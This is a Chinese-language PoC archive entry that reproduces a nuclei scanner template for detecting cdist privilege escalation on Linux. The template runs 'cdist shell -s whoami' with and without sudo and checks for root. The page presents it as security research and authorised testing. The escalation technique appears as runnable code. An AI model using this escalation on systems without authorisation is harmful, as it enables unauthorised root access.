---
title: 'privesc-cdist: Cdist - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Cdist
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-cdist.yaml
biupoc_url: https://poc.biu.life/ti/Pi7cwTfY_iszBIA0JhKDDk627dfH5C5qE8TSmgjW3g30rLNSWC1WJetptKFchoGbw1zrxMBsyS4b56FRyBpV
references:
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXX/privesc-cdist.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/code/privilege-escalation/linux/binary
---

# privesc-cdist: Cdist - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Pi7cwTfY_iszBIA0JhKDDk627dfH5C5qE8TSmgjW3g30rLNSWC1WJetptKFchoGbw1zrxMBsyS4b56FRyBpV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cdist
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

cdist is a free software configuration management tool for Unix-like systems. It manages nodes over SSH using the Bourne Shell, and does not require any additional software to be installed on target nodes.

## PoC

```yaml
id: privesc-cdist

info:
  name: Cdist - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    cdist is a free software configuration management tool for Unix-like systems. It manages nodes over SSH using the Bourne Shell, and does not require any additional software to be installed on target nodes.
  reference:
    - https://gtfobins.github.io/gtfobins/cdist/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,cdist,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      cdist shell -s whoami

  - engine:
      - sh
      - bash
    source: |
      sudo cdist shell -s whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100cfa29fa9d6ec8feab0ec2f0699290904b413f9d3c4df22f8005c5b864dea8a980220563a6a9dba54919b894ff069d2c82b84193c21def957c29f4905b97fc18e9a52:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-cdist-cdist-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-cdist-cdist-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-cdist.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXX/privesc-cdist.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/code/privilege-escalation/linux/binary
